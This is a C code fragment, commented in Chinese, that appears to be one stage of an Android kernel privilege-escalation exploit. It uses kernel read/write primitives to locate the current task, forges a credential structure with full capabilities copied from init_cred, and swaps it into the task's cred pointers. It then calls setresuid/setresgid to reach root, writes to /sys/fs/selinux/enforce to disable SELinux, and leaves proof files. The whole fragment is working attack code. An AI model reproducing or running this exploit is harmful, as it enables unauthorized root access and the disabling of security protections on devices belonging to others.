        /* ---------- 阶段 6（退出码探针版）：fake cred + setresgid/setresuid 注册 HKIP root ---------- */
        int uid0 = 0;
        {
          int rc = 0;
          pin_to_core(0);
          uint64_t off0 = 0;
          ssize_t o1 = noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0, taskp2 = 0;
          ssize_t o2 = noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          ssize_t o3 = noh_kread(hfd, (uintptr_t)eta, &taskp2, 8);
          int mypid = (int)getpid();
          (void)o1; (void)o3;
          if (!(o2 == 8 && taskp == taskp2 && taskp >= 0xffffffc000000000ULL && mypid > 0 && mypid < 0x8000)) return 27;
          uint64_t ic[20];
          memset(ic, 0, sizeof(ic));
          if (noh_kread(hfd, (uintptr_t)(g_text + OFF_INIT_CRED), ic, sizeof(ic)) != 160) return 28;
          unsigned char fc[160];
          memcpy(fc, ic, 160);
          uint64_t full_caps = ic[6];
          {
            uint32_t usage = 0x100;
            memcpy(fc, &usage, 4);
            for (int i = 0; i < 8; i++) { uint32_t v = 2000; memcpy(fc + 4 + i * 4, &v, 4); }
            uint64_t z = 0;
            memcpy(fc + 0x28, &z, 8);
            memcpy(fc + 0x30, &z, 8);
            memcpy(fc + 0x38, &full_caps, 8);
            memcpy(fc + 0x40, &full_caps, 8);
            memcpy(fc + 0x48, &z, 8);
          }
          uintptr_t fake_cred = payload_base + 0x4000;
          if (noh_kwrite(hfd, fake_cred, fc, 160) != 160) return 29;
          if (noh_kwrite(hfd, (uintptr_t)(taskp + OFF_TASK_REAL_CRED), &fake_cred, 8) != 8) return 30;
          if (noh_kwrite(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &fake_cred, 8) != 8) return 31;
          g_milestone = 32;
          int pfd = open("/data/local/tmp/stage6_progress.txt", O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC, 0666);
          int pfe = errno;
          if (pfd < 0) return 40 + (pfe > 25 ? 25 : pfe);
          errno = 0;
          ssize_t tw = write(pfd, "A\n", 2);
          int twe = errno;
          if (tw != 2) return 70 + (twe > 60 ? 60 : twe);
          errno = 0;
          long rg = syscall(SYS_setresgid, 0, 0, 0);
          int eg = errno;
          if (rg != 0) return 135 + (eg > 20 ? 20 : eg);
          errno = 0;
          long ru = syscall(SYS_setresuid, 0, 0, 0);
          int eu = errno;
          if (ru != 0) return 160 + (eu > 25 ? 25 : eu);
          uid_t u = getuid(); uid_t e2 = geteuid();
          if (u != 0 || e2 != 0) return 190;
          uid0 = 1;
          int efd = open("/sys/fs/selinux/enforce", O_WRONLY|O_CLOEXEC);
          int ee = errno;
          ssize_t ew = -1; int e_we = 0;
          if (efd >= 0) { errno = 0; ew = write(efd, "0\n", 2); e_we = errno; close(efd); }
          int pf = open("/data/local/tmp/stage6_proof.txt", O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC, 0644);
          int pe2 = errno;
          if (pf >= 0) {
            const char *m = "uid0\n";
            ssize_t w = write(pf, m, 5); (void)w;
            close(pf);
          }
          LOG("[*] stage6: uid0 reached enforce_open=%d(e%d) ew=%zd(e%d) proof_open=%d(e%d)",
              efd, ee, ew, e_we, pf, pe2);
          if (efd < 0) return 195 + (ee > 12 ? 12 : ee);
          if (ew != 2) return 210 + (e_we > 12 ? 12 : e_we);
          if (pf < 0) return 225 + (pe2 > 12 ? 12 : pe2);
          rc = 1;
          (void)rc;
        }
